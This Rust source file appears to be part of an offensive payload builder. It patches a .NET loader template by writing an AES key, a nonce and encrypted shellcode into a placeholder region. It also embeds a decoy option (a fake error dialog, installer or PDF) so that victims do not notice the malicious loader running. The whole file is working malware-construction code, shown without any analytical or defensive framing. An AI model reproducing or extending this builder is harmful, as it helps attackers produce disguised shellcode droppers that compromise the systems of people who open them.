const PLACEHOLDER_MARKER: [u8; 32] = [0xDE; 32];
const PLACEHOLDER_TOTAL: usize = 2 * 1024 * 1024; // 2 MB placeholder in template

#[derive(Clone, Copy, PartialEq)]
pub enum DecoyType {
    None = 0,
    Error = 1,
    Installer = 2,
    Pdf = 3,
}

impl DecoyType {
    pub fn from_str(s: &str) -> Result<Self, String> {
        match s {
            "none" => Ok(Self::None),
            "error" => Ok(Self::Error),
            "installer" => Ok(Self::Installer),
            "pdf" => Ok(Self::Pdf),
            other => Err(format!("unknown decoy type: {other}")),
        }
    }
}

pub fn patch_loader_template(
    template_bytes: &[u8],
    encrypted_shellcode: &[u8],
    aes_key: &[u8; 32],
    aes_nonce: &[u8; 12],
    decoy_type: DecoyType,
    decoy_data: Option<&[u8]>,
) -> Result<Vec<u8>, String> {
    let marker_offset = find_placeholder(template_bytes)
        .ok_or("cannot find placeholder marker in .NET template")?;

    let decoy_bytes = decoy_data.unwrap_or(&[]);

    // Payload layout:
    // [marker: 32 bytes (kept as-is for the .NET loader to find)]
    // [aes_key: 32 bytes]
    // [aes_nonce: 12 bytes]
    // [sc_len: 4 bytes LE]
    // [encrypted_shellcode: sc_len bytes]
    // [decoy_type: 1 byte]
    // [decoy_data_len: 4 bytes LE]
    // [decoy_data: N bytes]
    // [padding: fill remainder with 0x00]

    let payload_data_len = 32 + 32 + 12 + 4 + encrypted_shellcode.len() + 1 + 4 + decoy_bytes.len();
    if payload_data_len > PLACEHOLDER_TOTAL {
        return Err(format!(
            "payload ({} bytes) exceeds template placeholder ({} bytes)",
            payload_data_len, PLACEHOLDER_TOTAL
        ));
    }

    let mut result = template_bytes.to_vec();
    let mut offset = marker_offset;

    // Keep the marker so the .NET loader can find the payload
    offset += 32;

    // AES key
    result[offset..offset + 32].copy_from_slice(aes_key);
    offset += 32;

    // AES nonce
    result[offset..offset + 12].copy_from_slice(aes_nonce);
    offset += 12;

    // Shellcode length
    let sc_len = encrypted_shellcode.len() as u32;
    result[offset..offset + 4].copy_from_slice(&sc_len.to_le_bytes());
    offset += 4;

    // Encrypted shellcode
    result[offset..offset + encrypted_shellcode.len()].copy_from_slice(encrypted_shellcode);
    offset += encrypted_shellcode.len();

    // Decoy type
    result[offset] = decoy_type as u8;
    offset += 1;

    // Decoy data length
    let dd_len = decoy_bytes.len() as u32;
    result[offset..offset + 4].copy_from_slice(&dd_len.to_le_bytes());
    offset += 4;

    // Decoy data
    if !decoy_bytes.is_empty() {
        result[offset..offset + decoy_bytes.len()].copy_from_slice(decoy_bytes);
    }

    Ok(result)
}

fn find_placeholder(data: &[u8]) -> Option<usize> {
    data.windows(PLACEHOLDER_MARKER.len())
        .position(|w| w == PLACEHOLDER_MARKER)
}
